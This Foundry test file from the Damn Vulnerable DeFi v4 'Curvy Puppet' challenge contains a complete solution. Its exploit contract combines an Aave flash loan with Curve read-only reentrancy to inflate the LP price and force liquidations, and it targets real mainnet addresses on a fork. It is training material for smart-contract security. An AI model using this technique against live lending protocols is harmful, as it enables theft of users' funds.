// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {IPermit2} from "permit2/interfaces/IPermit2.sol";
import {WETH} from "solmate/tokens/WETH.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {CurvyPuppetLending, IERC20} from "../../src/curvy-puppet/CurvyPuppetLending.sol";
import {CurvyPuppetOracle} from "../../src/curvy-puppet/CurvyPuppetOracle.sol";
import {IStableSwap} from "../../src/curvy-puppet/IStableSwap.sol";

interface IWstETH {
    function wrap(uint256 _stETHAmount) external returns (uint256);
    function unwrap(uint256 _wstETHAmount) external returns (uint256);
    function stEthPerToken() external view returns (uint256);
}

interface IAaveV3Pool {
    function flashLoanSimple(
        address receiverAddress,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface ILido {
    function submit(address referral) external payable returns (uint256);
}

contract CurvyPuppetExploit {
    IAaveV3Pool constant aaveV3 = IAaveV3Pool(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
    IStableSwap constant curvePool = IStableSwap(0xDC24316b9AE028F1497c275EB9192a3Ea0f67022);
    IPermit2 constant permit2 = IPermit2(0x000000000022D473030F116dDEE9F6B43aC78BA3);
    IERC20 constant stETH = IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
    IWstETH constant wstETH = IWstETH(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0);
    WETH constant weth = WETH(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));

    CurvyPuppetLending immutable lending;
    address immutable treasury;
    address immutable target0;
    address immutable target1;
    address immutable target2;
    IERC20 immutable lpToken;

    bool liquidated;

    constructor(CurvyPuppetLending _lending, address _treasury, address t0, address t1, address t2) {
        lending = _lending;
        treasury = _treasury;
        target0 = t0;
        target1 = t1;
        target2 = t2;
        lpToken = IERC20(curvePool.lp_token());
    }

    function attack(uint256 wstETHAmount) external {
        // Flash loan wstETH from Aave V3
        aaveV3.flashLoanSimple(address(this), address(wstETH), wstETHAmount, "", 0);

        // After flash loan settled: send all recovered assets to treasury
        IERC20 dvt = IERC20(lending.collateralAsset());
        dvt.transfer(treasury, dvt.balanceOf(address(this)));
        lpToken.transfer(treasury, lpToken.balanceOf(address(this)));

        // Convert any remaining ETH to WETH
        if (address(this).balance > 0) {
            weth.deposit{value: address(this).balance}();
        }
        weth.transfer(treasury, weth.balanceOf(address(this)));
    }

    function executeOperation(
        address,
        uint256 amount,
        uint256 premium,
        address,
        bytes calldata
    ) external returns (bool) {
        uint256 repayAmount = amount + premium;

        // 1. Unwrap wstETH → stETH
        uint256 stETHReceived = wstETH.unwrap(amount);

        // 2. Add stETH to Curve pool → get LP tokens
        stETH.approve(address(curvePool), stETHReceived);
        uint256 lpReceived = curvePool.add_liquidity([uint256(0), stETHReceived], 0);

        // 3. Setup permit2 so lending contract can pull LP for liquidation repayment
        lpToken.approve(address(permit2), type(uint256).max);
        permit2.approve(address(lpToken), address(lending), type(uint160).max, type(uint48).max);

        // 4. Remove liquidity (keep 3 LP for liquidation repayment)
        //    This triggers receive() via ETH callback → liquidates during inflated VP
        uint256 removeAmount = lpReceived - 3e18;
        lpToken.approve(address(curvePool), removeAmount);
        curvePool.remove_liquidity(removeAmount, [uint256(0), uint256(0)]);

        // 5. After reentrancy callback returns:
        //    Exchange ETH → stETH on Curve (pool is stETH-heavy, gives >1:1 rate)
        uint256 ethBal = address(this).balance;
        if (ethBal > 0) {
            curvePool.exchange{value: ethBal}(0, 1, ethBal, 0);
        }

        // 6. Check if we have enough stETH. If short, use treasury WETH.
        uint256 neededStETH = repayAmount * wstETH.stEthPerToken() / 1e18 + 2;
        uint256 stETHBal = stETH.balanceOf(address(this));
        if (stETHBal < neededStETH) {
            uint256 shortfall = neededStETH - stETHBal;
            weth.withdraw(shortfall);
            curvePool.exchange{value: shortfall}(0, 1, shortfall, 0);
        }

        // 7. Wrap all stETH → wstETH for flash loan repayment
        stETHBal = stETH.balanceOf(address(this));
        stETH.approve(address(wstETH), stETHBal);
        wstETH.wrap(stETHBal);

        // 8. Approve wstETH for Aave V3 repayment
        IERC20(address(wstETH)).approve(address(aaveV3), repayAmount);

        return true;
    }

    // Called during Curve's remove_liquidity ETH transfer - VP is inflated here
    receive() external payable {
        if (!liquidated) {
            liquidated = true;
            lending.liquidate(target0);
            lending.liquidate(target1);
            lending.liquidate(target2);
        }
    }
}

contract CurvyPuppetChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address treasury = makeAddr("treasury");

    // Users' accounts
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address charlie = makeAddr("charlie");

    address constant ETH = address(0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE);

    // Relevant Ethereum mainnet addresses
    IPermit2 constant permit2 = IPermit2(0x000000000022D473030F116dDEE9F6B43aC78BA3);
    IStableSwap constant curvePool = IStableSwap(0xDC24316b9AE028F1497c275EB9192a3Ea0f67022);
    IERC20 constant stETH = IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
    WETH constant weth = WETH(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));

    uint256 constant TREASURY_WETH_BALANCE = 200e18;
    uint256 constant TREASURY_LP_BALANCE = 65e17;
    uint256 constant LENDER_INITIAL_LP_BALANCE = 1000e18;
    uint256 constant USER_INITIAL_COLLATERAL_BALANCE = 2500e18;
    uint256 constant USER_BORROW_AMOUNT = 1e18;
    uint256 constant ETHER_PRICE = 4000e18;
    uint256 constant DVT_PRICE = 10e18;

    DamnValuableToken dvt;
    CurvyPuppetLending lending;
    CurvyPuppetOracle oracle;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        // Fork from mainnet state at specific block
        vm.createSelectFork((vm.envString("MAINNET_FORKING_URL")), 20190356);

        startHoax(deployer);

        // Deploy DVT token (collateral asset in the lending contract)
        dvt = new DamnValuableToken();

        // Deploy price oracle and set prices for ETH and DVT
        oracle = new CurvyPuppetOracle();
        oracle.setPrice({asset: ETH, value: ETHER_PRICE, expiration: block.timestamp + 1 days});
        oracle.setPrice({asset: address(dvt), value: DVT_PRICE, expiration: block.timestamp + 1 days});

        // Deploy the lending contract. It will offer LP tokens, accepting DVT as collateral.
        lending = new CurvyPuppetLending({
            _collateralAsset: address(dvt),
            _curvePool: curvePool,
            _permit2: permit2,
            _oracle: oracle
        });

        // Fund treasury account with WETH and approve player's expenses
        deal(address(weth), treasury, TREASURY_WETH_BALANCE);

        // Fund lending pool and treasury with initial LP tokens
        vm.startPrank(0x4F48031B0EF8acCea3052Af00A3279fbA31b50D8); // impersonating mainnet LP token holder to simplify setup (:
        IERC20(curvePool.lp_token()).transfer(address(lending), LENDER_INITIAL_LP_BALANCE);
        IERC20(curvePool.lp_token()).transfer(treasury, TREASURY_LP_BALANCE);

        // Treasury approves assets to player
        vm.startPrank(treasury);
        weth.approve(player, TREASURY_WETH_BALANCE);
        IERC20(curvePool.lp_token()).approve(player, TREASURY_LP_BALANCE);

        // Users open 3 positions in the lending contract
        address[3] memory users = [alice, bob, charlie];
        for (uint256 i = 0; i < users.length; i++) {
            // Fund user with some collateral
            vm.startPrank(deployer);
            dvt.transfer(users[i], USER_INITIAL_COLLATERAL_BALANCE);
            // User deposits + borrows from lending contract
            _openPositionFor(users[i]);
        }
    }

    /**
     * Utility function used during setup of challenge to open users' positions in the lending contract
     */
    function _openPositionFor(address who) private {
        vm.startPrank(who);
        // Approve and deposit collateral
        address collateralAsset = lending.collateralAsset();
        // Allow permit2 handle token transfers
        IERC20(collateralAsset).approve(address(permit2), type(uint256).max);
        // Allow lending contract to pull collateral
        permit2.approve({
            token: lending.collateralAsset(),
            spender: address(lending),
            amount: uint160(USER_INITIAL_COLLATERAL_BALANCE),
            expiration: uint48(block.timestamp)
        });
        // Deposit collateral + borrow
        lending.deposit(USER_INITIAL_COLLATERAL_BALANCE);
        lending.borrow(USER_BORROW_AMOUNT);
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        // Player balances
        assertEq(dvt.balanceOf(player), 0);
        assertEq(stETH.balanceOf(player), 0);
        assertEq(weth.balanceOf(player), 0);
        assertEq(IERC20(curvePool.lp_token()).balanceOf(player), 0);

        // Treasury balances
        assertEq(dvt.balanceOf(treasury), 0);
        assertEq(stETH.balanceOf(treasury), 0);
        assertEq(weth.balanceOf(treasury), TREASURY_WETH_BALANCE);
        assertEq(IERC20(curvePool.lp_token()).balanceOf(treasury), TREASURY_LP_BALANCE);

        // Curve pool trades the expected assets
        assertEq(curvePool.coins(0), ETH);
        assertEq(curvePool.coins(1), address(stETH));

        // Correct collateral and borrow assets in lending contract
        assertEq(lending.collateralAsset(), address(dvt));
        assertEq(lending.borrowAsset(), curvePool.lp_token());

        // Users opened position in the lending contract
        address[3] memory users = [alice, bob, charlie];
        for (uint256 i = 0; i < users.length; i++) {
            uint256 collateralAmount = lending.getCollateralAmount(users[i]);
            uint256 borrowAmount = lending.getBorrowAmount(users[i]);
            assertEq(collateralAmount, USER_INITIAL_COLLATERAL_BALANCE);
            assertEq(borrowAmount, USER_BORROW_AMOUNT);

            // User is sufficiently collateralized
            assertGt(lending.getCollateralValue(collateralAmount) / lending.getBorrowValue(borrowAmount), 3);
        }
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_curvyPuppet() public checkSolvedByPlayer {
        // Deploy exploit contract
        CurvyPuppetExploit exploit = new CurvyPuppetExploit(lending, treasury, alice, bob, charlie);

        // Transfer treasury assets to exploit contract
        weth.transferFrom(treasury, address(exploit), TREASURY_WETH_BALANCE);
        IERC20(curvePool.lp_token()).transferFrom(treasury, address(exploit), TREASURY_LP_BALANCE);

        // Flash loan 250k wstETH → ~293k stETH → inflate VP via reentrancy → liquidate
        exploit.attack(250_000 ether);
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // All users' positions are closed
        address[3] memory users = [alice, bob, charlie];
        for (uint256 i = 0; i < users.length; i++) {
            assertEq(lending.getCollateralAmount(users[i]), 0, "User position still has collateral assets");
            assertEq(lending.getBorrowAmount(users[i]), 0, "User position still has borrowed assets");
        }

        // Treasury still has funds left
        assertGt(weth.balanceOf(treasury), 0, "Treasury doesn't have any WETH");
        assertGt(IERC20(curvePool.lp_token()).balanceOf(treasury), 0, "Treasury doesn't have any LP tokens left");
        assertEq(dvt.balanceOf(treasury), USER_INITIAL_COLLATERAL_BALANCE * 3, "Treasury doesn't have the users' DVT");

        // Player has nothing
        assertEq(dvt.balanceOf(player), 0, "Player still has DVT");
        assertEq(stETH.balanceOf(player), 0, "Player still has stETH");
        assertEq(weth.balanceOf(player), 0, "Player still has WETH");
        assertEq(IERC20(curvePool.lp_token()).balanceOf(player), 0, "Player still has LP tokens");
    }
}
